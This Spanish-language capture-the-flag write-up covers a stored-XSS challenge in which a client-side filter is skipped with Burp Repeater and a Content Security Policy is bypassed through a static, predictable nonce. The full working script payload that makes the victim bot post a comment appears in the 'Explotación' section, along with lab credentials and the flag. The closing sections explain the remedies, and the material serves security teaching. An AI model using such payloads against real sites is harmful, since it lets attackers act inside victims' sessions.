# Challenge — El blog de Pepe segurizado (Stored XSS con CSP → bypass por nonce estático)

## Consigna

Pepe "segurizó" su blog agregando filtros. Hay que volver a lograr que Pepe responda **"Voy a derogar la ley 1542-A"** y redactar un informe que incluya:

- Qué defensa implementó Pepe (qué filtra, reemplaza o bloquea) y cómo la descubrí (pruebas en Burp Repeater).
- La técnica de evasión y el payload final.
- Por qué la defensa es insuficiente: ¿validaba la entrada en lugar de codificar la salida? ¿Filtraba una lista negra? ¿Aplicaba el filtro una sola vez?
- La corrección correcta (output encoding contextual, CSP, flags de cookies) y por qué no se puede evadir con el mismo truco.

Es la continuación directa de *El blog de Pepe* (Objetivo 2): mismo mecanismo (login `teny`/`Teny1805`, comentarios almacenados, gatillo de ingeniería social que hace que el bot **Pepe** visite el blog), pero ahora con una capa de seguridad nueva.

---

## Reconocimiento y descubrimiento de la defensa

### Paso 1 — El servidor NO filtra ni codifica la entrada

Lo primero fue ver si el filtro estaba en el backend. Mapée igual que antes: login `POST /index.php` (`txtNombre`/`txtClave`/`btnIngresar` → 302), comentar `POST /comentarios.php` (`txtComentario`/`btnEnviar` → 302). Enviando comentarios por **Burp Repeater / petición directa** y midiendo cómo quedaban almacenados, comprobé que **todo se guarda crudo**:

- `<img src=x onerror=alert(1)>`, `<script>…</script>`, `<svg onload=…>`, comillas simples y dobles, `&` → **ninguno** es escapado ni recortado por el servidor (la longitud almacenada ≈ la longitud enviada).

Un detalle clave de **Burp Repeater**: desde el **navegador**, el formulario **bloquea** postear un `<img onerror=…>` (hay una validación de entrada en **JavaScript del lado del cliente**). Pero mandando el **mismo** cuerpo por Repeater:

```
POST /comentarios.php HTTP/2
Host: chl-<uuid>-blog-pepe-segurizado.softwareseguro.com.ar
Cookie: PHPSESSID=…
Content-Type: application/x-www-form-urlencoded

txtComentario=<img src=x onerror=alert(1)>&btnEnviar=Enviar
```

→ **302**, comentario **almacenado tal cual**. Primera conclusión: la "seguridad" de entrada es **solo del cliente** y se evade con una petición directa; el servidor **ni valida ni codifica la salida**.

### Paso 2 — Nada ejecuta: aparece la CSP

Pese a estar el `<img onerror>` crudo en el HTML, al cargar la página **no ejecutaba** (la imagen salía rota pero el handler no corría), y mi `<script>` quedaba inerte. Inspeccionando el elemento en el DOM, el `onerror` **seguía presente e intacto** — no había sanitizador que lo quitara. Entonces el bloqueo era de **ejecución**, no de almacenamiento.

Lo confirmé en la **Consola** de DevTools al recargar `comentarios.php`:

```
Executing inline event handler violates the following Content Security Policy directive
'script-src 'strict-dynamic' 'nonce-NDM5OTA=''. … The action has been blocked.
Executing inline script violates the following Content Security Policy directive
'script-src 'strict-dynamic' 'nonce-NDM5OTA=''. … The action has been blocked.
```

La defensa real es una **Content-Security-Policy**, entregada en un `<meta>` del HTML (no en cabecera HTTP, por eso no la vi con `curl -I`):

```html
<meta http-equiv="Content-Security-Policy"
      content="default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'strict-dynamic' 'nonce-NDM5OTA='">
```

- `script-src 'strict-dynamic' 'nonce-NDM5OTA='` → solo ejecuta scripts que lleven el **nonce** correcto (o scripts creados dinámicamente por uno que sí lo tenga). **Sin** `unsafe-inline`: los handlers inline (`onerror`, `onload`) y los `<script>` sin nonce quedan bloqueados.

### Paso 3 — El nonce es predecible (estático)

El nonce `NDM5OTA=` es **base64 de `"43990"`** — un número corto, no un valor aleatorio. Y, recargando varias veces, **nunca cambia**: es **estático**. Ese es el agujero: un nonce de CSP tiene que ser **único e impredecible por respuesta**; uno fijo equivale a regalar `unsafe-inline` a cualquiera que lea una sola vez el HTML.

---

## Explotación — bypass de CSP con el nonce estático

Como el nonce es el mismo en todas las respuestas (incluida la que verá Pepe), puedo inyectar un comentario que contenga un `<script>` **con ese nonce**. La página es **server-rendered** (el error *"Executing inline script…"* prueba que mis `<script>` se parsean como scripts reales, solo que sin nonce la CSP los bloquea), así que un `<script>` con el nonce válido se parsea **y ejecuta**. Con `'strict-dynamic'`, además, ese script queda "de confianza".

### Payload final

```html
<script nonce="NDM5OTA=">
fetch('comentarios.php',{
  method:'POST',
  headers:{'Content-Type':'application/x-www-form-urlencoded'},
  credentials:'include',
  body:'txtComentario='+encodeURIComponent('Voy a derogar la ley 1542-A')+'&btnEnviar=Enviar'
})
</script>
```

Lo envié por Repeater (salteando el filtro del cliente) con el cuerpo:

```
txtComentario=<script nonce="NDM5OTA=">fetch('comentarios.php',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},credentials:'include',body:'txtComentario='+encodeURIComponent('Voy a derogar la ley 1542-A')+'&btnEnviar=Enviar'})</script>&btnEnviar=Enviar
```

Notas:
- El `fetch` es **same-origin** → permitido por `default-src 'self'` (no hay `connect-src`, cae al default).
- Usé solo comillas simples y el nonce entre comillas dobles; el servidor no escapa ninguna, así que el payload llega intacto.
- **Verificación sin gastar el gatillo:** primero puse un payload de prueba que hacía `document.title='XSSOK'`. Al recargar **mi** sesión, el título de la pestaña cambió a `XSSOK` → el script corrió pese a la CSP. Confirmado el bypass, pasé al payload real.

### Disparo a Pepe y resultado

Con el payload almacenado, usé el campo de ingeniería social del enunciado (dominio del blog) para forzar la visita de Pepe. Su navegador parseó la página, la CSP **aceptó mi script por el nonce**, y el `fetch` publicó el comentario **en la sesión de Pepe**:

```
Usuario: pepe
Voy a derogar la ley 1542-A
```

Banner de victoria:

> **GANASTE: `c4c309a13c8fc4c5f48e72e4154dc812`**

Desafío superado ✅

---

## Por qué la defensa de Pepe es insuficiente

Respondiendo las preguntas del enunciado:

- **¿Validaba la entrada en lugar de codificar la salida?** Sí, y mal. La única validación de entrada estaba en **JavaScript del cliente** (el formulario bloqueaba tags), que se **evade con una petición directa** (Repeater/`curl`): es una barrera cosmética. El servidor **no codifica la salida** (guarda y refleja el comentario crudo), que es lo único que de verdad corta el XSS.
- **¿Filtraba una lista negra?** El filtro del cliente bloqueaba ciertos patrones (una blacklist), pero da igual: no corre del lado servidor, así que no filtra nada real.
- **¿Aplicaba el filtro una sola vez / tenía un punto único de falla?** La verdadera protección (la CSP) descansaba **enteramente en el nonce**, y el nonce era **estático y predecible** (`base64("43990")`, igual en cada respuesta). Un nonce fijo rompe toda la CSP de una: el atacante lo lee una vez y lo reusa en un `<script>` inyectado. La CSP con `strict-dynamic` estaba **bien pensada** pero **mal implementada** por el nonce.

En resumen: Pepe apostó todo a **una sola capa** (la CSP) y encima la implementó con un nonce no aleatorio, sin arreglar la causa raíz (salida sin codificar).

---

## La corrección correcta

- **Codificación de salida contextual (lo principal):** escapar cada comentario al renderizarlo con `htmlspecialchars($texto, ENT_QUOTES)`. Con esto, `<script nonce=…>` o `<img onerror=…>` quedan como **texto inerte** (`&lt;script…`), no como elementos. **El truco del nonce no sirve** porque el payload nunca llega a ser un `<script>` vivo: no hay etiqueta que ejecutar, lleve el nonce que lleve.
- **CSP con nonce aleatorio por respuesta:** mantener `script-src 'strict-dynamic' 'nonce-<random>'` pero generando el nonce con un CSPRNG (`base64(random_bytes(16))`) **nuevo en cada carga**. Así el atacante no puede incrustar un nonce válido en un comentario almacenado: cuando Pepe cargue, el nonce será otro y el `<script>` inyectado quedará bloqueado. Es la **defensa en profundidad** que acompaña (no reemplaza) al encoding.
- **Validación/sanitización del lado servidor** si se quiere permitir HTML (DOMPurify/HTMLPurifier con lista blanca). Nunca confiar en una validación que corre solo en el navegador.
- **Flags de cookies:** la cookie de sesión ya es `HttpOnly` (bien), sumar `Secure` y `SameSite`. Aclaración: `HttpOnly` **no** frenaba este ataque — no robé la cookie, el `fetch` la **usa** sola; mitiga el robo del token, no el XSS.

La lección del objetivo: **la CSP es una segunda línea, no la primera.** La primera es codificar la salida. Y una CSP solo vale lo que vale su nonce: si el nonce es estático o predecible, la política entera se cae con el mismo XSS que pretendía frenar.
